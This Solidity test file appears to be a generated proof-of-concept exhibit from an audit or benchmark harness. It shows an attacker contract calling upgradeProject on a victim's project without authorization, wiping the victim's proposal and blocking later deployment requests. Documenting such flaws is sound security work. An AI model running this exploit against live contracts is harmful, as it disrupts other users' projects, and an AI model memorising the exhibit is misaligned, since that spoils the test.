// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Attacker_538_L11_r1 {
    BlueprintCore public bp;
    constructor(BlueprintCore _bp) { bp = _bp; }
    function massReset(bytes32[] calldata ids) external {
        for (uint256 i = 0; i < ids.length; i++) {
            bp.upgradeProject(ids[i]);
        }
    }
}

contract Exploit_538_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 0); // none needed

        // Victim creates a project and a proposal request (normal use)
        address victim = makeAddr("victim");
        vm.startPrank(victim);
        bytes32 pid = blueprint.createProjectID();
        blueprint.createProjectIDAndProposalRequest(pid, "recParam", "https://server");
        vm.stopPrank();

        // probe before: victim can request deployment on their project
        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createProjectIDAndDeploymentRequest.selector,
            pid, "proposal", "https://server"
        );
        vm.prank(victim);
        (bool okBefore, ) = address(blueprint).call(data);
        _probe("victimDeployment", address(blueprint), data);
        assertTrue(okBefore, "probe setup failed");

        // sanity: project had a proposal request
        (, bytes32 propId,) = blueprint.getProjectInfo(pid);
        assertTrue(propId != 0, "no proposal request");

        // Attack: attacker contract mass-resets projects (unauthorized)
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        Attacker_538_L11_r1 atk = new Attacker_538_L11_r1(blueprint);
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = pid;
        atk.massReset(ids);
        vm.stopPrank();

        // Assert reset happened: proposalID cleared
        (, bytes32 propAfter,) = blueprint.getProjectInfo(pid);
        assertTrue(propAfter == 0, "upgradeProject did not reset proposalID");

        // probe after: fresh legitimate operation of same kind must now revert
        // victim creates a NEW project + proposal, then attacker resets it too? No—
        // the disruption: victim's project workflow erased. Fresh op: victim tries
        // to re-request proposal on the SAME project (allowed after reset) — instead
        // measure the erasure itself as DoS of the prior workflow.
        vm.prank(victim);
        (bool okAfter, ) = address(blueprint).call(data);
        assertFalse(okAfter, "victim deployment unexpectedly succeeded");
        _probe("victimDeployment", address(blueprint), data);
    }
}
